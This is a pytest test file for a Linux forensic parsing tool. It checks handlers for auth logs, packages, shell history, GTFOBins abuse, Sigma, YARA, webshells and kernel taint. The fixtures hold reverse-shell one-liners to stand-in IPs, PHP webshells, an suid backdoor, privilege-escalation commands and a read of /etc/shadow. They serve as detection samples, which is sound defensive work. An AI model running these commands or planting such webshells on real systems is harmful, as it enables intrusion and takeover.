def test_handler_anomalies(tmp_path):
    from artifact_engine.handlers import lin_anomalies
    lr = _lr(tmp_path)
    (lr / "system" / "hidden_files.txt").write_text("/tmp/.hidden\n", encoding="utf-8")
    (lr / "system" / "getcap_-r.txt").write_text("/bin/ping cap_net_raw=ep\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_anomalies.run(_ctx(tmp_path, out))
    text = (out / "alert_file_anomalies.csv").read_text(encoding="utf-8")
    assert "hidden_file,/tmp/.hidden," in text
    assert "file_capability,/bin/ping,cap_net_raw=ep" in text


def test_handler_auth_dispatch_by_proc(tmp_path):
    """sshd/cron 'session opened' lines must NOT be misread as su/sudo events."""
    from artifact_engine.handlers import lin_auth
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    (log / "auth.log").write_text(
        "2026-05-24T00:06:48.4+02:00 app01 sshd[74397]: Accepted password for root from 10.0.0.9 port 55099 ssh2\n"
        "2026-05-24T00:06:48.5+02:00 app01 sshd[74397]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)\n"
        "2026-05-24T00:07:00.0+02:00 app01 sshd[74398]: Failed password for invalid user oracle from 8.8.8.8 port 4444 ssh2\n"
        "2026-05-24T00:08:00.0+02:00 app01 sudo:   bruce : TTY=pts/0 ; PWD=/home ; USER=root ; COMMAND=/bin/cat /etc/shadow\n"
        "2026-05-24T00:09:00.0+02:00 app01 su[999]: pam_unix(su:session): session opened for user root(uid=0) by bruce(uid=1000)\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_auth.run(_ctx(tmp_path, out))
    rows = (out / "art_log_auth.csv").read_text(encoding="utf-8").splitlines()
    body = "\n".join(rows)
    assert sum(1 for r in rows if ",su," in r) == 1            # only the real su line
    assert "ssh_accepted,root,10.0.0.9,password port 55099" in body
    assert "ssh_failed,oracle,8.8.8.8,port 4444" in body
    assert "sudo,bruce,,/bin/cat /etc/shadow" in body
    assert "su,root,," in body                                  # (uid=0) stripped
    assert "root(uid=0)" not in body                            # decoration removed


def test_handler_auth_flags_a_guess_that_worked_and_a_new_account(tmp_path):
    """Two flags, both rare on real hosts: the first login accepted from a source
    after five failures from it, and an account created. A success resets the
    count; root logins and su to root are routine and stay unflagged."""
    import csv

    from artifact_engine.handlers import lin_auth
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    t = "2026-05-24T00:0{}:00.0+02:00 app01 "
    fail = t + "sshd[1]: Failed password for jdoe from {} port 4444 ssh2\n"
    ok = t + "sshd[2]: Accepted password for {} from {} port 5555 ssh2\n"
    lines = [fail.format(0, "203.0.113.9")] * 4
    lines += [fail.format(1, "198.51.100.7")] * 5          # another source: its own count
    lines += [t.format(2) + "sshd[3]: Failed password for invalid user admin from "
              "203.0.113.9 port 4445 ssh2\n"]               # the fifth from this one
    lines += [ok.format(3, "jdoe", "203.0.113.9"), ok.format(4, "jdoe", "203.0.113.9"),
              ok.format(5, "root", "10.0.0.9"),
              t.format(6) + "su[9]: pam_unix(su:session): session opened for user root(uid=0)"
              " by jdoe(uid=1000)\n",
              t.format(7) + "useradd[7]: new user: name=backup2, UID=1001, GID=1001, "
              "home=/home/backup2, shell=/bin/bash\n"]
    # three guesses at unknown accounts are six sshd lines; still three failures
    for i in range(3):
        lines += [f"2026-05-24T00:08:0{i}.0+02:00 app01 sshd[4]: Invalid user oracle from "
                  "192.0.2.4 port 4444\n",
                  fail.format(8, "192.0.2.4").replace("for jdoe", "for invalid user oracle")]
    lines += [ok.format(9, "jdoe", "192.0.2.4")]
    # repeats a rotation would leave are dropped, so make each failure line distinct
    lines = [ln.replace("port 4444", f"port {4000 + i}") for i, ln in enumerate(lines)]
    (log / "auth.log").write_text("".join(lines), encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_auth.run(_ctx(tmp_path, out))
    with open(out / "art_log_auth.csv", encoding="utf-8", newline="") as fh:
        flagged = [(r["event"], r["user"], r["source_ip"], r["reason"])
                   for r in csv.DictReader(fh) if r["suspicious"] == "yes"]
    assert flagged == [
        ("ssh_accepted", "jdoe", "203.0.113.9", "accepted after 5 failed logins from this source"),
        ("user_add", "backup2", "", "account created")]


def test_handler_packages_dpkg_and_verify(tmp_path):
    from artifact_engine.handlers import lin_packages
    pk = (_lr(tmp_path) / "packages")
    pk.mkdir(parents=True, exist_ok=True)
    (pk / "dpkg_-l.txt").write_text(
        "Desired=Unknown/Install/Remove/Purge/Hold\n"
        "||/ Name           Version      Architecture Description\n"
        "ii  nginx          1.24.0-1     amd64        web server\n"
        "rc  oldpkg         1.0          amd64        removed, config remains\n",
        encoding="utf-8",
    )
    (pk / "dpkg_-V.txt").write_text(
        "??5?????? c /etc/nginx/nginx.conf\n"
        "missing     /usr/bin/important\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_packages.run(_ctx(tmp_path, out))
    pkgs = (out / "art_packages.csv").read_text(encoding="utf-8")
    assert "nginx,1.24.0-1,amd64,dpkg," in pkgs
    assert "oldpkg" not in pkgs                          # 'rc' (not installed) excluded
    ver = (out / "art_package_verify.csv").read_text(encoding="utf-8")
    assert "dpkg,??5??????,c,/etc/nginx/nginx.conf" in ver
    assert "dpkg,missing,,/usr/bin/important" in ver


def test_handler_packages_rpm(tmp_path):
    from artifact_engine.handlers import lin_packages
    pk = (_lr(tmp_path) / "packages")
    pk.mkdir(parents=True, exist_ok=True)
    (pk / "rpm_-q_-a_--queryformat_installtime_name_version_release.txt").write_text(
        "1702565235~libfstrm0~0.6.1-150300.9.3.1\n", encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_packages.run(_ctx(tmp_path, out))
    pkgs = (out / "art_packages.csv").read_text(encoding="utf-8")
    assert "libfstrm0,0.6.1-150300.9.3.1,,rpm,2023-12-14 14:47:15" in pkgs


def test_handler_hashes_join(tmp_path):
    from artifact_engine.handlers import lin_hashes
    he = tmp_path / "hash_executables"
    he.mkdir()
    (he / "hash_executables.md5").write_text("aaa  /bin/ls\nbbb  /tmp/x\n", encoding="utf-8")
    (he / "hash_executables.sha1").write_text("ccc  /bin/ls\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_hashes.run(_ctx(tmp_path, out))
    text = (out / "art_executable_hashes.csv").read_text(encoding="utf-8")
    assert "/bin/ls,aaa,ccc" in text
    assert "/tmp/x,bbb," in text          # md5 only, sha1 blank


def test_handler_bodyfile_epoch_and_pipe(tmp_path):
    from artifact_engine.handlers import lin_bodyfile
    bf = tmp_path / "bodyfile"
    bf.mkdir()
    (bf / "bodyfile.txt").write_text(
        "0|/var|9568257|drwxr-xr-x|0|0|4096|1779800549|1772324917|1772324917|1694157736\n"
        "0|/tmp/a|b|c.txt|5|drwx|0|0|10|100|200|300|400\n",   # filename contains '|'
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_bodyfile.run(_ctx(tmp_path, out))
    rows = (out / "art_bodyfile.csv").read_text(encoding="utf-8").splitlines()
    assert rows[0] == "name,inode,mode,uid,gid,size,atime_utc,mtime_utc,ctime_utc,crtime_utc"
    assert "/var,9568257,drwxr-xr-x,0,0,4096,2026-05-26 13:02:29," in rows[1]
    assert any(r.startswith("/tmp/a|b|c.txt,") for r in rows[2:])   # '|' in name preserved


def test_bodyfile_times_are_converted_once_and_identically(tmp_path, monkeypatch):
    """v0.7.119 remembers each epoch string's answer (the values repeat in
    bursts); every cell must still be exactly what `_iso` gives, through
    repeats, odd values and the cache filling up and being emptied."""
    import csv
    import random

    from artifact_engine.handlers import lin_bodyfile
    monkeypatch.setattr(lin_bodyfile, "_CACHE_MAX", 7)
    rnd = random.Random(3)
    pool = ["0", "-5", "abc", "", " 1700000000", "99999999999999", "1694157736",
            *[str(1_700_000_000 + i * 3600) for i in range(20)]]
    lines = []
    for i in range(400):
        t = [rnd.choice(pool) for _ in range(4)]
        lines.append(f"0|/f{i}|{i}|-rw-r--r--|0|0|1|" + "|".join(t))
    bf = tmp_path / "bodyfile"
    bf.mkdir()
    (bf / "bodyfile.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    calls = []
    real = lin_bodyfile._iso
    monkeypatch.setattr(lin_bodyfile, "_iso", lambda e: calls.append(e) or real(e))
    lin_bodyfile.run(_ctx(tmp_path, out))
    with (out / "art_bodyfile.csv").open(encoding="utf-8", newline="") as fh:
        got = [r[6:] for r in list(csv.reader(fh))[1:]]
    assert got == [[real(x) for x in ln.split("|")[7:]] for ln in lines]
    assert len(calls) < 4 * len(lines)          # remembered, not recomputed
    assert len(calls) > len(set(calls))         # and bounded: emptied when full


# --------------------------------------------------------------------------- #
# Linux review polish
# --------------------------------------------------------------------------- #
def test_handler_bash_multi_shell_and_histtimeformat(tmp_path):
    from artifact_engine.handlers import lin_bash
    home = tmp_path / "[root]" / "home" / "bob"
    home.mkdir(parents=True)
    # v0.7.146: the epoch marker times the ONE command after it; a `#` line that
    # is not an epoch is a comment, and a command with no marker has no time
    (home / ".bash_history").write_text(
        "#1700000000\nwhoami\nid\n# not a time\n#1700000060\nuname -a\n", encoding="utf-8")
    (home / ".zsh_history").write_text(
        ": 1700000120:0;curl http://evil\nls\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_bash.run(_ctx(tmp_path, out))
    text = (out / "art_shell_history.csv").read_text(encoding="utf-8")
    assert "bob,bash,2023-11-14 22:13:20,,,whoami" in text
    assert "bob,bash,,,,id" in text
    assert "bob,bash,2023-11-14 22:14:20,,,uname -a" in text
    assert "bob,zsh,2023-11-14 22:15:20,,,curl http://evil" in text   # zsh prefix stripped
    assert "bob,zsh,,,,ls" in text
    assert "#1700000000" not in text and "not a time" not in text


def test_handler_gtfobins_history_abuse(tmp_path):
    """GTFOBins scanner flags the exploitation fragment (find -exec sh, awk system,
    reverse shell, pty upgrade, vim escape, suid backdoor), marks sudo privesc, and
    leaves benign commands -- including a plain find -- untouched."""
    import csv as _csv

    from artifact_engine.handlers import lin_gtfobins
    home = tmp_path / "[root]" / "home" / "bob"
    home.mkdir(parents=True)
    (home / ".bash_history").write_text(
        "ls -la\n"
        "sudo apt-get update\n"
        "find /var/log -name '*.log'\n"                        # benign find -> no match
        "find / -name id -exec /bin/sh \\;\n"                  # shell escape
        "awk 'BEGIN{system(\"/bin/sh\")}'\n"                   # awk system()
        "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"             # reverse shell
        "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n"   # pty shell upgrade
        "vim -c ':!/bin/sh'\n"                                 # vim shell escape
        "chmod u+s /bin/bash\n"                                # suid backdoor
        "sudo find / -name x -exec bash \\;\n",                # privesc via sudo
        encoding="utf-8")
    out = tmp_path / "CSVs" / "Detections"
    lin_gtfobins.run(_ctx(tmp_path, out))

    rows = list(_csv.DictReader((out / "alert_gtfobins.csv").open(encoding="utf-8")))
    by_bin: dict[str, list] = {}
    for r in rows:
        by_bin.setdefault(r["binary"], []).append(r)
    assert {"find", "awk", "bash", "python", "vim", "chmod"} <= set(by_bin)
    # functions assigned correctly
    assert by_bin["bash"][0]["function"] == "reverse-shell"
    assert by_bin["awk"][0]["function"] == "shell"
    assert by_bin["chmod"][0]["function"] == "suid"
    # sudo turns a shell escape into a flagged privesc; the plain find is not
    assert [r for r in by_bin["find"] if r["sudo"] == "yes"]
    assert [r for r in by_bin["find"] if r["sudo"] != "yes"]
    # reverse shell is the most severe -> sorts first
    assert rows[0]["function"] == "reverse-shell"
    # benign commands (incl. a real find) never appear
    cmds = {r["command_line"] for r in rows}
    assert "ls -la" not in cmds
    assert "sudo apt-get update" not in cmds
    assert "find /var/log -name '*.log'" not in cmds


def test_handler_gtfobins_benign_history_writes_nothing(tmp_path):
    from artifact_engine.handlers import lin_gtfobins
    home = tmp_path / "[root]" / "home" / "bob"
    home.mkdir(parents=True)
    (home / ".bash_history").write_text(
        "ls -la\ncd /var/log\nsudo systemctl restart nginx\nvim /etc/hosts\n",
        encoding="utf-8")
    out = tmp_path / "CSVs" / "Detections"
    lin_gtfobins.run(_ctx(tmp_path, out))
    assert not (out / "alert_gtfobins.csv").exists()   # 0-row policy: no clutter file


def test_handler_anomalies_suspicious_flag(tmp_path):
    from artifact_engine.handlers import lin_anomalies
    lr = _lr(tmp_path)
    (lr / "system" / "hidden_files.txt").write_text(
        "/tmp/.x\n/home/bob/.bashrc\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_anomalies.run(_ctx(tmp_path, out))
    lines = (out / "alert_file_anomalies.csv").read_text(encoding="utf-8").splitlines()
    assert lines[0].endswith("suspicious")
    assert "hidden_file,/tmp/.x,,yes" in lines
    assert "hidden_file,/home/bob/.bashrc,," in lines
    assert lines.index("hidden_file,/tmp/.x,,yes") < \
        lines.index("hidden_file,/home/bob/.bashrc,,")   # suspicious sorted first


def test_handler_anomalies_leaves_out_container_storage_and_the_collectors_output(tmp_path):
    """v0.7.143: an image layer's unknown uids, /run and dot-files are the image's,
    and a collector's output tree is a copy. Neither is listed; each tree is one
    `excluded` row with its count."""
    import csv

    from artifact_engine.handlers import lin_anomalies
    lr = _lr(tmp_path)
    (lr / "system" / "user_name_unknown_files.txt").write_text(
        "/run/k3s/containerd/io.containerd.runtime.v2.task/k8s.io/abc/rootfs/tmp/x\n"
        "/run/k3s/containerd/io.containerd.runtime.v2.task/k8s.io/abc/rootfs/etc/y\n"
        "/var/lib/docker/overlay2/def/diff/opt/z\n"
        "/srv/data/report.bin\n", encoding="utf-8")
    (lr / "system" / "hidden_files.txt").write_text(
        "/home/jdoe/uac/uac-host-01/[root]/tmp/.x\n/tmp/.x\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_anomalies.run(_ctx(tmp_path, out))
    with open(out / "alert_file_anomalies.csv", encoding="utf-8", newline="") as fh:
        rows = [(r["indicator"], r["path"], r["detail"].split(" ")[0], r["suspicious"])
                for r in csv.DictReader(fh)]
    assert rows == [
        ("hidden_file", "/tmp/.x", "", "yes"),
        ("excluded", "/home/jdoe/uac", "1", ""),
        ("excluded", "/run/k3s", "2", ""),
        ("excluded", "/var/lib/docker", "1", ""),
        ("unknown_user_owner", "/srv/data/report.bin", "", ""),
    ]


def test_handler_auth_reads_gzip(tmp_path):
    import gzip

    from artifact_engine.handlers import lin_auth
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    with gzip.open(log / "auth.log.2.gz", "wt", encoding="utf-8") as fh:
        fh.write("2026-05-01T00:00:00+02:00 h sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2\n")
    out = tmp_path / "CSVs"
    lin_auth.run(_ctx(tmp_path, out))
    assert "ssh_failed,root,1.2.3.4,port 22" in (out / "art_log_auth.csv").read_text(encoding="utf-8")


def test_handler_machineinfo_enriched(tmp_path):
    import json

    from artifact_engine.handlers import lin_machineinfo
    lr = _lr(tmp_path)
    (lr / "network" / "hostnamectl.txt").write_text(" Static hostname: h\n", encoding="utf-8")
    (lr / "hardware").mkdir()
    (lr / "hardware" / "lscpu.txt").write_text(
        "CPU(s):       8\nModel name:   Intel Xeon Gold 5220R\n", encoding="utf-8")
    (lr / "system" / "free.txt").write_text(
        "         total used\nMem:  16375632 100\nSwap: 0 0\n", encoding="utf-8")
    (lr / "system" / "last.txt").write_text(
        "reboot   system boot  6.8.0  Fri May 22 14:50   still running\n", encoding="utf-8")
    (tmp_path / "[root]" / "etc").mkdir(parents=True)
    (tmp_path / "[root]" / "etc" / "timezone").write_text("Europe/Madrid\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_machineinfo.run(_ctx(tmp_path, out))
    info = json.loads((out / "art_machine_info.json").read_text(encoding="utf-8"))
    assert info["timezone"] == "Europe/Madrid"
    assert info["cpu"] == "Intel Xeon Gold 5220R"
    assert info["cpu_count"] == "8"
    assert info["memory"] == "15.6 GiB"
    assert info["boot_time"] == "Fri May 22 14:50"


# --------------------------------------------------------------------------- #
# Sigma detections (pysigma over raw UAC logs)
# --------------------------------------------------------------------------- #
def test_sigma_engine_compiles_bundled_rules():
    from artifact_engine.core import sigma_engine
    sigma_engine.load_rules.cache_clear()
    rules = sigma_engine.load_rules()
    assert len(rules) > 50                                  # bundled SigmaHQ linux ruleset
    tables = {r.table for r in rules}
    assert {"auditd", "syslog"} <= tables
    assert all(r.sql.startswith("SELECT * FROM ") for r in rules)
    assert all("<TABLE_NAME>" not in r.sql for r in rules)   # placeholder substituted
    # the logsource `service` is spliced into the SQL and the ruleset is refreshed
    # from upstream, so it is whitelisted, not trusted: a quote would break the query
    # and the rule would be silently counted as "skipped"
    assert all(sigma_engine._SAFE_SERVICE.fullmatch(r.service) for r in rules if r.service)
    for bad in ("o'brien", "a b", "x;DROP", "%", "a" * 65, ""):
        assert not sigma_engine._SAFE_SERVICE.fullmatch(bad)
    # every service-scoped syslog rule really did get the `proc` constraint (the
    # anti-FP guard that stops cron's 'REPLACE' matching unrelated daemons)
    scoped = [r for r in rules if r.table == "syslog" and r.service]
    assert scoped and all("proc LIKE '%" in r.sql for r in scoped)


def test_sigma_auditd_flatten_synthesises_process_fields():
    from artifact_engine.handlers.lin_sigma import _parse_auditd
    rows = _parse_auditd([
        'type=SYSCALL msg=audit(1700000000.1:42): arch=c000003e syscall=59 uid=0 exe="/usr/bin/nc" comm="nc"',
        'type=EXECVE msg=audit(1700000000.1:42): argc=3 a0="nc" a1="-e" a2=2F62696E2F7368',  # /bin/sh in hex
        'type=CWD msg=audit(1700000000.1:42): cwd="/root"',
    ])
    syscall_row = next(r for r in rows if r["type"] == "SYSCALL")
    assert syscall_row["SYSCALL"] == "execve"                # number 59 -> name
    assert syscall_row["Image"] == "/usr/bin/nc"
    assert syscall_row["CommandLine"] == "nc -e /bin/sh"     # hex arg decoded
    assert syscall_row["CurrentDirectory"] == "/root"
    assert "syscall" not in syscall_row                       # lowercase dropped (case clash)


def test_sigma_handler_detects_and_respects_service(tmp_path, monkeypatch):
    from artifact_engine.core.sigma_engine import CompiledRule
    from artifact_engine.handlers import lin_sigma

    rules = (
        CompiledRule("Reverse shell via nc", "high", "id1", "attack.t1059", "auditd", "",
                     "SELECT * FROM auditd WHERE CommandLine LIKE '%nc -e%'"),
        CompiledRule("SSH failed password", "medium", "id2", "", "syslog", "sshd",
                     "SELECT * FROM syslog WHERE proc LIKE '%sshd%' AND (message LIKE '%Failed password%')"),
    )
    monkeypatch.setattr(lin_sigma, "load_rules", lambda custom=None, fork=None: rules)

    log = tmp_path / "[root]" / "var" / "log"
    (log / "audit").mkdir(parents=True)
    (log / "audit" / "audit.log").write_text(
        'type=SYSCALL msg=audit(1700000000.1:42): syscall=59 uid=0 exe="/usr/bin/nc"\n'
        'type=EXECVE msg=audit(1700000000.1:42): argc=3 a0="nc" a1="-e" a2="/bin/sh"\n',
        encoding="utf-8")
    (log / "auth.log").write_text(
        "2026-05-24T00:00:00+02:00 h sshd[1]: Failed password for root from 8.8.8.8 port 22 ssh2\n"
        "2026-05-24T00:00:01+02:00 h cron[9]: Failed password lookalike in cron\n",  # not sshd -> must NOT match
        encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_sigma.run(_ctx(tmp_path, out))
    text = (out / "alert_log_sigma.csv").read_text(encoding="utf-8")
    assert "high,Reverse shell via nc," in text
    assert "medium,SSH failed password," in text
    assert text.count("SSH failed password") == 1            # cron lookalike excluded by service


def test_sigma_repeats_of_one_match_are_one_row_with_count_and_span(tmp_path, monkeypatch):
    """v0.7.139: the same rule on the same message is one row, not one per line."""
    import csv

    from artifact_engine.core.sigma_engine import CompiledRule
    from artifact_engine.handlers import lin_sigma

    rules = (CompiledRule("Modifying Crontab", "medium", "id3", "", "syslog", "cron",
                          "SELECT * FROM syslog WHERE proc LIKE '%cron%' AND (message LIKE '%REPLACE%')"),)
    monkeypatch.setattr(lin_sigma, "load_rules", lambda custom=None, fork=None: rules)
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    # the host's zone and when the acquisition ran: a yearless local stamp to UTC
    (tmp_path / "[root]" / "etc").mkdir()
    (tmp_path / "[root]" / "etc" / "timezone").write_text("Europe/Madrid\n", encoding="utf-8")
    (tmp_path / "uac.log").write_text("2023-11-20 10:00:00 +0100 UAC started\n",
                                      encoding="utf-8")
    (log / "syslog").write_text(
        "Nov 14 22:00:00 HOST-01 crontab[101]: (root) REPLACE (root)\n"
        "Nov 14 22:05:00 HOST-01 crontab[102]: (root) REPLACE (root)\n"
        "Nov 14 22:07:00 HOST-01 crontab[103]: (jdoe) REPLACE (jdoe)\n"
        "Nov 14 22:10:00 HOST-01 crontab[104]: (root) REPLACE (root)\n",
        encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_sigma.run(_ctx(tmp_path, out))
    with open(out / "alert_log_sigma.csv", encoding="utf-8", newline="") as fh:
        rows = list(csv.DictReader(fh))
    assert [(r["first_seen_utc"], r["last_seen_utc"], r["count"], r["match"]) for r in rows] == [
        ("2023-11-14 21:00:00", "2023-11-14 21:10:00", "3",
         "Nov 14 22:00:00 HOST-01 crontab[101]: (root) REPLACE (root)"),
        ("2023-11-14 21:07:00", "2023-11-14 21:07:00", "1",
         "Nov 14 22:07:00 HOST-01 crontab[103]: (jdoe) REPLACE (jdoe)"),
    ]


def test_sigma_handler_no_logs_is_clean(tmp_path):
    from artifact_engine.handlers import lin_sigma
    (tmp_path / "[root]").mkdir()
    lin_sigma.run(_ctx(tmp_path, tmp_path / "CSVs"))          # no var/log -> must not raise
    # no detections -> no CSV (a header-only file is just clutter)
    assert not (tmp_path / "CSVs" / "alert_log_sigma.csv").exists()


def test_write_csv_suppresses_empty(tmp_path):
    from artifact_engine.handlers._lincommon import write_csv
    write_csv(tmp_path, "empty.csv", ["a", "b"], [])
    assert not (tmp_path / "empty.csv").exists()             # 0 rows -> no file
    write_csv(tmp_path, "full.csv", ["a", "b"], [["1", "2"]])
    assert (tmp_path / "full.csv").exists()                  # rows -> file written


def test_handler_yara_matches_and_prunes_collector(tmp_path):
    import shutil

    import pytest
    pytest.importorskip("yara")
    from artifact_engine.config import DATA_DIR

    # Isolated rules dir: only the committed bundled rules, never whatever
    # `aeng setup` may have downloaded into the real assets dir (determinism).
    rules_dir = tmp_path / "assets" / "yara"
    rules_dir.mkdir(parents=True)
    for yar in (DATA_DIR / "assets" / "yara").glob("*.yar"):
        shutil.copy(yar, rules_dir / yar.name)

    rootd = tmp_path / "[root]"
    tmpd = rootd / "tmp"
    tmpd.mkdir(parents=True)
    (tmpd / "evil.php").write_text("<?php @system($_GET['c']); ?>", encoding="utf-8")
    (tmpd / "drop.sh").write_text("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n", encoding="utf-8")
    # collector + THOR subtrees carry malware-looking content -> must be pruned
    coll = rootd / "tmp" / "incibe" / "uac-3.1.0"
    coll.mkdir(parents=True)
    (coll / "x.php").write_text("<?php @eval($_POST['c']); ?>", encoding="utf-8")
    thor = rootd / "tmp" / "incibe" / "thor10-pack" / "signatures"
    thor.mkdir(parents=True)
    (thor / "rev.txt").write_text("nc -e /bin/sh 1.2.3.4 4444\n", encoding="utf-8")
    # benign file -> no match
    (tmpd / "ok.php").write_text("<?php echo json_encode($data); ?>", encoding="utf-8")

    ctx = ParserContext(evidence=tmp_path, out=tmp_path / "CSVs", tools=tmp_path,
                        assets=tmp_path / "assets", machine_name="h", volume="live", log=None)
    p = ParserManifest(id="yara", handler="artifact_engine.handlers.lin_yara:run")
    r = run_parser(p, ctx)
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "alert_yara.csv").read_text(encoding="utf-8")
    assert "webshell_php_input_to_exec,,tmp/evil.php" in out
    assert "revshell_dev_tcp,,tmp/drop.sh" in out
    assert "uac-3.1.0" not in out          # collector subtree pruned
    assert "thor10-pack" not in out        # THOR subtree pruned
    assert "ok.php" not in out             # benign spared


def test_handler_webshells_detects_and_spares_benign(tmp_path):
    www = tmp_path / "[root]" / "var" / "www" / "html"
    www.mkdir(parents=True)
    (www / "shell.php").write_text("<?php @eval($_POST['c']); ?>", encoding="utf-8")
    (www / "index.php").write_text(
        "<?php $x = base64_decode($config); echo system('uptime'); ?>", encoding="utf-8")
    (www / ".htaccess").write_text("php_value auto_prepend_file /tmp/.x/p.php\n", encoding="utf-8")

    p = ParserManifest(id="webshells",
                       handler="artifact_engine.handlers.lin_webshells:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "alert_webshells.csv").read_text(encoding="utf-8")
    assert "var/www/html/shell.php" in out and "input_to_exec" in out
    assert "htaccess_handler" in out                 # auto_prepend_file flagged
    # index.php uses base64_decode/system but NOT on a request superglobal -> spared
    assert "var/www/html/index.php" not in out


def test_handler_webshells_skips_without_web_root(tmp_path):
    (tmp_path / "[root]" / "etc").mkdir(parents=True)
    p = ParserManifest(id="webshells",
                       handler="artifact_engine.handlers.lin_webshells:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "skipped"
    assert not (tmp_path / "CSVs" / "alert_webshells.csv").exists()


def _utmp_record(ut_type, line, user, host, sec):
    import struct
    r = bytearray(384)
    struct.pack_into("<i", r, 0, ut_type)
    r[8:8 + len(line)] = line.encode()
    r[44:44 + len(user)] = user.encode()
    r[76:76 + len(host)] = host.encode()
    struct.pack_into("<i", r, 340, sec)
    return bytes(r)


def test_handler_btmp_parses_failed_logins(tmp_path):
    logdir = tmp_path / "[root]" / "var" / "log"
    logdir.mkdir(parents=True)
    (logdir / "btmp").write_bytes(
        _utmp_record(6, "ssh:notty", "root", "45.66.33.21", 1700000000)
        + _utmp_record(6, "ssh:notty", "admin", "45.66.33.21", 1700000060))

    p = ParserManifest(id="logins", handler="artifact_engine.handlers.lin_logins:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_logins.csv").read_text(encoding="utf-8")
    assert "failed,LOGIN_PROCESS,root,ssh:notty,45.66.33.21,btmp,[root]" in out
    assert "failed,LOGIN_PROCESS,admin,ssh:notty,45.66.33.21,btmp,[root]" in out
    assert "2023-11-14" in out                       # timestamp decoded


def test_handler_anomalies_world_writable(tmp_path):
    from artifact_engine.handlers import lin_anomalies
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "world_writable_files.txt").write_text(
        "/tmp/sess.lock\n"                              # expected temp -> skipped
        "/var/www/html/shell.php\n"                     # writable script -> flagged
        "/var/www/html/uploads/photo.jpg\n"             # inert image -> skipped
        "/.snapshots/5/snapshot/etc/x.sh\n", encoding="utf-8")  # snapshot -> skipped
    (sysd / "world_writable_directories.txt").write_text(
        "/etc/cron.d\n"                                 # system dir -> flagged
        "/var/www/html/uploads/2016\n", encoding="utf-8")  # webroot churn -> skipped

    lin_anomalies.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "alert_file_anomalies.csv").read_text(encoding="utf-8")
    assert "world_writable_file,/var/www/html/shell.php,,yes" in out   # writable .php -> flagged
    assert "/tmp/sess.lock" not in out                 # expected temp skipped
    assert "photo.jpg" not in out                      # inert image skipped
    assert "x.sh" not in out                           # snapshot copy skipped
    assert "world_writable_dir,/etc/cron.d,,yes" in out                # system dir -> flagged
    assert "uploads/2016" not in out                   # non-system dir skipped


def test_handler_kernel_modules_and_taint(tmp_path):
    from artifact_engine.handlers import lin_kernel
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "lsmod.txt").write_text(
        "Module                  Size  Used by\n"
        "evil_lkm               12288  0\n"
        "xfs                  2000000  2 dm_mod\n", encoding="utf-8")
    # 12288 = bit13 (unsigned_module) + bit12 (out_of_tree_module)
    (sysd / "cat_proc_sys_kernel_tainted.txt").write_text("12288\n", encoding="utf-8")
    (sysd / "core_pattern.txt").write_text("|/tmp/.x/collect %p\n", encoding="utf-8")

    lin_kernel.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_kernel_modules.csv").read_text(encoding="utf-8")
    assert "taint,unsigned_module,bit 13,yes" in out          # rootkit-relevant -> flagged
    assert "taint,out_of_tree_module,bit 12," in out          # common -> listed, not flagged
    assert "taint,taint_value,12288 = out_of_tree_module + unsigned_module,yes" in out
    assert "core_pattern,core_pattern,|/tmp/.x/collect %p,yes" in out  # non-standard handler
    assert "module,evil_lkm,size=12288 used_by_count=0," in out
    assert "module,xfs,size=2000000 used_by_count=2 used_by=dm_mod," in out


def test_a_taint_with_no_module_bit_is_not_flagged_and_says_what_it_is(tmp_path):
    """v0.7.170: the raw value was flagged whenever it was not zero, so a SUSE
    kernel's "externally supported" bit was a finding on every such host. Bits
    past kernel.org's list are named, not flagged."""
    from artifact_engine.handlers import lin_kernel
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
    (sysd / "cat_proc_sys_kernel_tainted.txt").write_text(
        f"{(1 << 16) | (1 << 31)}\n", encoding="utf-8")
    lin_kernel.run(_ctx(tmp_path, tmp_path / "CSVs"))
    out = (tmp_path / "CSVs" / "art_kernel_modules.csv").read_text(encoding="utf-8")
    assert "taint,taint_value,2147549184 = aux_tainted + distro_bit_31," in out
    assert 'taint,distro_bit_31,"bit 31: not a kernel.org flag' in out
    assert ",yes" not in out


def test_an_out_of_tree_module_alone_still_flags_the_value(tmp_path):
    """Found by review: on a kernel without module signing bit 13 is never set, and
    an LKM's only trace is out-of-tree (12) or proprietary (0). Those rows stay
    unflagged (NVIDIA, DKMS), the raw value does not."""
    from artifact_engine.handlers import lin_kernel
    sysd = tmp_path / "live_response" / "system"
    sysd.mkdir(parents=True)
